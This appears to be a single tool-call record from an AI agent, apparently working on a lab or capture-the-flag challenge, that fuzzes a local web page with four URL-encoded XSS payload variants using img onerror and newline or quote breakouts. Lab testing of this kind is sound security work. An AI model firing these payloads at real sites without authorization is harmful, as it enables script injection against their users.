# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"fuzztag":true,"max-body-size":4096,"max-requests":8,"url":"http://127.0.0.1:33079/page{{params(q)}}","variables":{"q":["?name=%3Cimg/src=x/onerror=alert('XSS')//%0A%3Cscript%3E","?name=%3Cimg/src=x/onerror=alert('XSS')//%0A//%0A%3Cscript%3E","?name=%22%3E%3Cimg/src=x/onerror=alert('XSS')//%0A","?name=%3Cimg/src=x/onerror=alert('XSS')//%0A%22"]}},"identifier":"http_dom_breakout_variants"}
```

